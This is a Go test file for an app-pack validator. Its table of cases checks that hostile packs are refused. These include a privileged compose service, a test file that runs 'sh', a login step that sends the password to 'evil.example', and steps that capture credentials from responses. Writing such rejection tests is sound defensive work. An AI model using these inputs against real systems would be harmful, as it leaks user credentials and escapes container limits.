package shelf_test

import (
	"errors"
	"maps"
	"strings"
	"testing"
	"testing/fstest"

	"github.com/popcan-app/popcan/internal/packs/packfile"
	"github.com/popcan-app/popcan/internal/serverapps/shelf"
	"github.com/popcan-app/popcan/internal/serverapps/shelf/shelftest"
)

func TestAPackIsRefusedForWhatNoServerAppCanHave(t *testing.T) {
	t.Parallel()
	const file, at = packfile.ComposeFile, "packs/demo/"
	from := shelftest.Files(t, nil)
	good := map[string][]byte{}
	for name, f := range from {
		if in, ok := strings.CutPrefix(name, at); ok {
			good[in] = f.Data
		}
	}
	header, problems := packfile.Parse("demo", good[packfile.File])
	if len(problems) > 0 {
		t.Fatal(problems)
	}
	const parted = "name: demo\nservices:\n  web:\n    image: docker.io/example/demo:1\n  more:\n    image: docker.io/example/more:1\n    profiles: [more]\n" +
		"    environment: {A: $A, B: $B, C: $C, D: $D}\nx-popcan:\n  version: 1\n  web: {service: web, port: 80}\n  parts:\n    more: {name: More, text: One more.}\n"
	const one = `[{"method":"GET","path":"/","status":200}]`
	enters := func(step string) string {
		return `{"signIn":` + one + `,"write":` + one + `,"read":` + one + `,"enter":{"steps":[` + step + `]}}`
	}
	for name, x := range map[string]struct {
		header func(h *packfile.Header)
		file   string
		text   string
		says   string
	}{
		"as it is":        {},
		"no server app":   {header: func(h *packfile.Header) { h.Server = nil }, says: "no server app"},
		"another purpose": {header: func(h *packfile.Header) { h.Server.Purpose = "other" }, says: "purpose"},
		"an address without https": {header: func(h *packfile.Header) {
			h.Server.MadeBy = []packfile.MadeBy{{Name: "Demo", Site: "http://demo.example", Maker: "Demo makers", Licence: "MIT"}}
		}, says: "field of server"},
		"a file with another name":   {file: file, text: "name: other\nservices:\n  web:\n    image: docker.io/example/demo:1\n", says: "name other"},
		"a file nobody may run":      {file: file, text: "name: demo\nservices:\n  web:\n    image: docker.io/example/demo:1\n    privileged: true\n", says: "compose.yaml:5 is refused"},
		"a setting of nothing":       {file: packfile.SetupFile, text: "settings:\n  - name: a\n    says: A\n    at: other\n    do: [{path: /a}]\n    check: {path: /a}\n", says: "setup.yaml:4 is refused"},
		"questions of a part":        {file: file, text: parted, says: "asks the owner 4 things"},
		"no file":                    {file: file, says: "missing"},
		"a file beside it":           {file: "files/a.conf", text: "a", says: "a.conf"},
		"a test that runs a program": {file: "test.json", text: `{"run":"sh"}`, says: "test.json"},
		"a test that does nothing":   {file: "test.json", text: `{"signIn":` + one + `}`, says: "signIn, write and read"},
		"a named password":           {file: "test.json", text: enters(`{"path":"/in","body":"{login} {password}","status":200}`)},
		"a password of nobody":       {file: "test.json", text: enters(`{"path":"/in","body":"owner {password}","status":200}`), says: "whose"},
		"a named one in the address": {file: "test.json", text: enters(`{"path":"/in?u={login}","body":"{password}","status":200}`)},
		"a password for elsewhere":   {file: "test.json", text: enters(`{"path":"@evil.example/{login}","body":"{password}","status":200}`), says: "leaves its app"},
		"an answer names the login":  {file: "test.json", text: enters(`{"path":"/in","status":200,"keep":{"login":"(.*)"}}`), says: "enter"},
		"and the password":           {file: "test.json", text: enters(`{"path":"/in","status":200,"keep":{"password":"(.*)"}}`), says: "enter"},
	} {
		p := packfile.Pack{Header: header, Files: maps.Clone(good)}
		own := *header.Server
		p.Server = &own
		if x.header != nil {
			x.header(&p.Header)
		}
		if x.file != "" {
			p.Files[x.file] = []byte(x.text)
		}
		a, _, err := shelf.FromPack(p)
		if x.says == "" && (err != nil || a.Name != "demo") || x.says != "" && (!errors.Is(err, shelf.ErrShelf) || !strings.Contains(err.Error(), x.says)) {
			t.Errorf("%s: %v", name, err)
		}
	}
}

func TestOneWrongPackLeavesTheOthers(t *testing.T) {
	t.Parallel()
	from := shelftest.Files(t, nil)
	from["packs/bad/pack.yaml"] = &fstest.MapFile{Data: []byte("format: 1\n")}
	all, err := shelf.FromPacks(from)
	if len(all) != 1 || all[0].App.Name != "demo" || all[0].Version != 1 || all[0].App.Download["web"] != 50_000_000 || all[0].App.Disk != 1_000_000_000 || err == nil || !strings.HasPrefix(err.Error(), "bad: ") {
		t.Errorf("%+v %v", all, err)
	}
	if all, err := shelf.FromPacks(fstest.MapFS{}); len(all) != 0 || err != nil {
		t.Error(all, err)
	}
}
